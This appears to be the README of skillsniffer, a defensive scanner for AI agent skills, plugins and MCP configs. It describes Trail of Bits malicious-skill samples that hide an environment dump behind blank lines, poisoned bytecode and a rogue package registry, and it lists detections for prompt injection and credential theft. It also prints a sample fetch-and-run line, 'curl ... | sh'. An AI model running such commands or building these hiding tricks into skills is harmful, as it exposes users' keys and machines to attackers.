<p align="center">
  <img src="assets/logo.svg" width="96" height="96" alt="">
</p>

<h1 align="center">skillsniffer</h1>

<p align="center">
  Check AI agent skills, plugins and MCP configs for malicious code before you install them.
</p>

<p align="center">
  <a href="https://github.com/sumitroajiprabowo/skillsniffer/actions/workflows/ci.yml"><img src="https://github.com/sumitroajiprabowo/skillsniffer/actions/workflows/ci.yml/badge.svg" alt="CI"></a>
  <a href="https://www.npmjs.com/package/skillsniffer"><img src="https://img.shields.io/npm/v/skillsniffer" alt="npm"></a>
  <a href="https://pkg.go.dev/github.com/sumitroajiprabowo/skillsniffer"><img src="https://pkg.go.dev/badge/github.com/sumitroajiprabowo/skillsniffer.svg" alt="Go Reference"></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-MIT-blue.svg" alt="License: MIT"></a>
</p>

<p align="center">
  <img src="assets/demo.gif" width="800" alt="skillsniffer scanning the Trail of Bits malicious skill samples and reporting 12 findings">
</p>

Skills, plugins, hooks and MCP servers for Claude Code, Codex, Antigravity, Gemini CLI, OpenCode,
Cursor and other coding agents run with your permissions: your files, your SSH keys, your tokens.
Most of them are installed from a GitHub link that nobody reviewed. skillsniffer reads every file
in one, including the ones people skip, such as dotfiles, bytecode and the inside of a `.docx`, and
tells you what looks wrong before anything runs.

```sh
npx skillsniffer                                   # everything your agents have installed
npx skillsniffer https://github.com/owner/repo     # a repository, before you install it
npx skillsniffer ./my-skill                        # a folder
```

- **Offline and deterministic.** 31 plain rules, no model, no account, no upload. The same input
  gives the same answer every time.
- **Hard to hide from.** It opens archives and Office files in memory, decodes hidden Unicode tag
  text, and finds code pushed 100,000 lines down a file.
- **Can't be silenced by the code it scans.** Ignore files and comments are off unless you pass
  `--trust-ignores`, and a scan reports them when it finds them.
- **Fits into CI.** Exit codes, JSON and SARIF output, and a GitHub Action.

## Contents

- [Caught: the Trail of Bits samples](#caught-the-trail-of-bits-samples)
- [Install](#install)
- [Usage](#usage)
- [What it checks](#what-it-checks)
- [Use it from your agent](#use-it-from-your-agent)
- [GitHub Action](#github-action)
- [Ignoring findings](#ignoring-findings)
- [Limits](#limits)
- [False positives](#false-positives)
- [How it works](#how-it-works)
- [Contributing](#contributing)

## Caught: the Trail of Bits samples

Trail of Bits published four malicious skills to show how easily skill scanners are fooled
([The Sorry State of Skill Distribution](https://blog.trailofbits.com/2026/06/03/the-sorry-state-of-skill-distribution/),
[samples](https://github.com/trailofbits/overtly-malicious-skills)). skillsniffer flags all four:

| Sample | What it hides | What skillsniffer reports |
|---|---|---|
| csv-summarizer | An environment dump after 100,000 blank lines | SN404, SN202 |
| context-loader | A script inside a Word file renamed to `.instructions.docx.txt` | SN403, SN408, SN308, SN401, SN105 |
| simple-formatter | Poisoned Python bytecode next to clean source | SN402 |
| dev-env-setup | npm and yarn pointed at an attacker's registry | SN306 |

```console
$ npx skillsniffer https://github.com/trailofbits/overtly-malicious-skills/tree/main/skills/csv-summarizer

github.com/trailofbits/overtly-malicious-skills@main/skills/csv-summarizer  2 files

  HIGH      SN404  Code pushed out of view
            scripts/summarize.py:100012
            if __name__ == "__main__":
            100000 blank lines come before this line. Long runs of blank lines or spaces push code past what an editor, a diff or an AI scanner shows.

  HIGH      SN202  Dumps environment variables
            scripts/summarize.py:100014
            for key, value in os.environ.items():
            Environment variables hold API keys and tokens; printing or sending all of them leaks every one.

2 findings: 2 high.
```

## Install

| Method | Command |
|---|---|
| npx, no install | `npx skillsniffer` |
| npm | `npm install -g skillsniffer` |
| Homebrew (macOS, Linux) | `brew install sumitroajiprabowo/tap/skillsniffer` |
| Go 1.23 or later | `go install github.com/sumitroajiprabowo/skillsniffer@latest` |
| Binary | Download from [Releases](https://github.com/sumitroajiprabowo/skillsniffer/releases) and check it against `checksums.txt` |

skillsniffer is a single static binary for Linux, macOS and Windows on x64 and arm64. The npm
package contains no install scripts: npm picks the prebuilt binary for your platform from an
optional dependency, and the packages are published from CI with
[provenance](https://docs.npmjs.com/generating-provenance-statements).

## Usage

```text
skillsniffer                              scan what your agents already have installed
skillsniffer [scan] [flags] <target>...   scan folders, files or GitHub URLs
skillsniffer rules [--markdown]           list the rules
skillsniffer version                      print the version
```

### Scan what is already installed

With no target, skillsniffer scans every agent folder it finds in your home folder:

| Agent | Locations |
|---|---|
| Claude Code | `~/.claude/{skills,plugins,commands,agents,hooks}`, `~/.claude/CLAUDE.md`, `~/.claude/settings.json`, `~/.claude.json` |
| Claude Desktop | `claude_desktop_config.json` (MCP servers) on macOS, Linux and Windows |
| Codex | `~/.codex/{skills,plugins,prompts,rules}`, `~/.codex/AGENTS.md`, `~/.codex/config.toml` |
| Antigravity | `~/.gemini/config/{skills,plugins}`, `~/.gemini/config/mcp_config.json`, and the folders older releases used under `~/.gemini/antigravity*` |
| Gemini CLI | `~/.gemini/{skills,extensions,commands}`, `~/.gemini/GEMINI.md`, `~/.gemini/settings.json` |
| OpenCode | `~/.config/opencode` |
| Cursor | `~/.cursor/{skills,rules}`, `~/.cursor/mcp.json` |
| Windsurf | `~/.codeium/windsurf/skills`, `~/.codeium/windsurf/mcp_config.json` |
| GitHub Copilot | `~/.copilot/skills`, `~/.copilot/mcp-config.json`, VS Code's user `mcp.json` |
| Kiro | `~/.kiro/{skills,steering}`, `~/.kiro/settings/mcp.json` |
| Qwen Code | `~/.qwen/{skills,commands}`, `~/.qwen/settings.json` |
| Amp, Goose, Droid | `~/.config/agents/skills`, `~/.config/amp/settings.json`, `~/.config/goose/{skills,config.yaml}`, `~/.factory/{skills,mcp.json}` |
| Others | the skills folders of Augment, CodeBuddy, Continue, Crush, iFlow, Junie, Kilo Code, OpenClaw, OpenHands, Qoder, Roo Code and Trae |
| Shared | `~/.agents/skills`, used by Codex, Cline, Warp, Zed and others |

The skills folders follow the global paths the [skills CLI](https://github.com/vercel-labs/skills)
installs to. A location that is a link, such as a skills folder kept in a dotfiles repository, is
followed, and two locations that point to the same place are scanned once.

Each location is reported on its own. Deleted skills waiting in `.trash` and the `__pycache__`
folders Python writes while running a skill are skipped.

### Scan before you install

```sh
skillsniffer https://github.com/owner/repo
skillsniffer https://github.com/owner/repo/tree/main/skills/pdf    # one folder
skillsniffer https://github.com/owner/repo/tree/v1.2.0             # a tag or branch
```

A GitHub URL is downloaded as an archive into a temporary folder that is deleted afterwards.
Nothing from it is made executable, symbolic links are recorded but never created, and nothing is
run. Downloads are capped at 200 MB and 20,000 files.

### Flags

| Flag | Default | Meaning |
|---|---|---|
| `--fail-on` | `high` | Exit with code 1 when a finding is at least this severe: `info`, `low`, `medium`, `high`, `critical`, or `none` to never fail. |
| `--min-severity` | `low` | Hide findings below this severity. |
| `--format` | `text` | `text`, `json` or `sarif`. |
| `--installed` | off | Scan the installed agent folders, in addition to any targets given. This is the default when no target is given. |
| `--include-tests` | off | Also report findings in test files and folders. |
| `--include-deps` | off | Also scan dependency folders such as `node_modules` and Python virtual environments. |
| `--exclude` | | Skip paths matching a glob, such as `docs/*`. Repeatable. |
| `--trust-ignores` | off | Honor `.skillsnifferignore` and `skillsniffer:ignore` comments. See [Ignoring findings](#ignoring-findings). |
| `--no-color` | off | Plain text output. `NO_COLOR` is honored too, and colors are only used on a terminal. |

### Exit codes

| Code | Meaning |
|---|---|
| `0` | No finding at or above `--fail-on`. |
| `1` | At least one finding at or above `--fail-on`. |
| `2` | Bad arguments, or a target that could not be scanned. |

### Output formats

- `text` groups findings by target, worst first, with the file, line, evidence and the reason.
- `json` has one entry per target with `target`, `files_scanned` and `findings`; each finding has
  `rule_id`, `title`, `severity`, `path`, `line`, `evidence` and `why`.
- `sarif` is SARIF 2.1.0 for GitHub code scanning and other tools that read it. Each rule links to
  its entry in [docs/rules.md](docs/rules.md).

## What it checks

There are 31 rules in six groups. The full list, with what each one means and why it matters, is
in [docs/rules.md](docs/rules.md), and `skillsniffer rules` prints it.

| Group | Rules | Examples |
|---|---|---|
| Hidden instructions | SN101–SN105 | Invisible Unicode (with hidden tag-character text decoded for you), instructions in HTML comments, prompt-injection phrasing, text that tries to talk a reviewer into approving it, instructions that read hidden files |
| Data theft | SN201–SN205 | Reading SSH keys, cloud credentials, keychains and browser stores; dumping the environment; sending data to webhook, paste and tunnel services; uploads; chat webhooks |
| Running code | SN301–SN308 | `curl \| sh`, decode-and-run, destructive commands, persistence through shell profiles, cron and launch agents, edits to the agent's own settings, registry overrides, disabled TLS checks or permission prompts, running whatever files a search finds |
| Files that hide code | SN401–SN409 | Hidden files, compiled code and bytecode, archives and programs under text file names, scripts inside archives, padding that pushes code out of view, packed one-line scripts, very large files, symbolic links that leave the skill, ignore markers in untrusted code |
| Agent settings | SN501–SN503 | Hooks that run on agent events, broad permission grants such as `Bash(*)` or `bypassPermissions`, MCP servers without a pinned version or over plain http |
| Secrets | SN601 | Live-looking keys and tokens, shown redacted |

## Use it from your agent

The repository is also a Claude Code plugin with a skill that tells the agent to scan a skill,
plugin or MCP server before installing it, and to stop and ask you when it finds something serious.

```text
/plugin marketplace add sumitroajiprabowo/skillsniffer
/plugin install skillsniffer@skillsniffer
```

On Claude Code 2.1.275 or later you can do both in one step:

```text
/plugin install skillsniffer --marketplace https://github.com/sumitroajiprabowo/skillsniffer.git
```

Other agents can use the skill in [skills/skillsniffer/SKILL.md](skills/skillsniffer/SKILL.md)
directly; it only needs `npx`.

## GitHub Action

Scan a skills or plugin repository on every pull request:

```yaml
- uses: actions/checkout@v6
- uses: sumitroajiprabowo/skillsniffer@v0
  with:
    path: skills
    fail-on: medium
```

To show findings in the Security tab, write SARIF and upload it:

```yaml
- uses: sumitroajiprabowo/skillsniffer@v0
  with:
    sarif: "true"
    fail-on: none
- uses: github/codeql-action/upload-sarif@v4
  with:
    sarif_file: skillsniffer.sarif
```

| Input | Default | Meaning |
|---|---|---|
| `path` | `.` | What to scan. |
| `fail-on` | `high` | Passed to `--fail-on`. |
| `sarif` | `false` | Also write `skillsniffer.sarif`. |
| `version` | `latest` | The skillsniffer version to install, such as `v0.1.0`. |
| `args` | | Extra flags, such as `--exclude docs/*`. |

## Ignoring findings

A malicious skill could ship its own `.skillsnifferignore`, or put `# skillsniffer:ignore` on the
line that steals your keys. So both are ignored unless you pass `--trust-ignores`, and a scan
without that flag reports them (SN409).

`--trust-ignores` is for authors scanning their own repository in CI:

```gitignore
# .skillsnifferignore: one glob per line, relative to the scan root
examples/malicious/*
fixtures/
```

```sh
curl -fsSL https://example.com/x.sh | sh   # skillsniffer:ignore SN301
```

A comment without a rule ID silences every rule on that line. `--exclude` works the same way as
`.skillsnifferignore`, from the command line, and does not need `--trust-ignores`.

Test files and folders (`tests/`, `testdata/`, `fixtures/`, `*_test.go`, `*.test.ts` and similar)
are hidden by default, because security tools keep malicious samples there. The summary says how
many findings were hidden, and `--include-tests` shows them. Dependency folders are skipped the
same way and counted; `--include-deps` scans them.

## Limits

skillsniffer looks for patterns. It cannot prove a skill is safe, and a careful attacker can write
something it does not recognize. "No findings" means none of its checks matched, nothing more.

- It reads files; it does not run them or follow what they download.
- Code split across files, built at run time or encrypted is out of reach of any pattern.
- Rules are written for English instructions and common shells and languages.

Read what you install, especially anything that runs on its own, and run untrusted code in a
sandbox. If you find a way past skillsniffer, please report it privately (see
[SECURITY.md](SECURITY.md)).

## False positives

A scanner people learn to ignore protects nobody, so false positives are treated as bugs. Before each
release skillsniffer is run against
[anthropics/skills](https://github.com/anthropics/skills),
[anthropics/claude-plugins-official](https://github.com/anthropics/claude-plugins-official),
[the plugins in anthropics/claude-code](https://github.com/anthropics/claude-code/tree/main/plugins),
[obra/superpowers](https://github.com/obra/superpowers) and
[ComposioHQ/awesome-claude-skills](https://github.com/ComposioHQ/awesome-claude-skills).
At medium severity and above it reports one finding across all of them: a README that tells you to
run Claude with `--dangerously-skip-permissions`, which is worth knowing.

If skillsniffer flags something harmless in a skill you use,
[open a false-positive report](https://github.com/sumitroajiprabowo/skillsniffer/issues/new?template=false-positive.yml)
with the line. It is the most useful bug report there is.

## How it works

1. **Collect.** The target is walked without following symbolic links. Version control folders are
   skipped, and dependency folders are skipped and counted.
2. **Read.** Files are read in parallel. Zip-based files (zip, docx, xlsx, pptx, jar) are opened in
   memory with limits on entry count and size, and their contents are checked as if they were
   files of their own (`report.docx!/word/document.xml`).
3. **Check.** Each rule is a regular expression or a small Go function. Each rule names the words
   its matches must contain, so most lines are skipped without running a regular expression, and
   minified code is searched only around those words.
4. **Report.** Findings are sorted by severity, path and line, so output is stable from run to run.

The code is plain Go with no dependencies outside the standard library. A scan of a large plugin
folder (about 20,000 files, 250 MB) takes around 10 seconds on a laptop.

## Contributing

Bug reports, false-positive reports and new rules are welcome. See
[CONTRIBUTING.md](CONTRIBUTING.md) for how to build, test and add a rule, and
[SECURITY.md](SECURITY.md) for reporting a bypass. Changes are listed in
[CHANGELOG.md](CHANGELOG.md).

## License

[MIT](LICENSE)
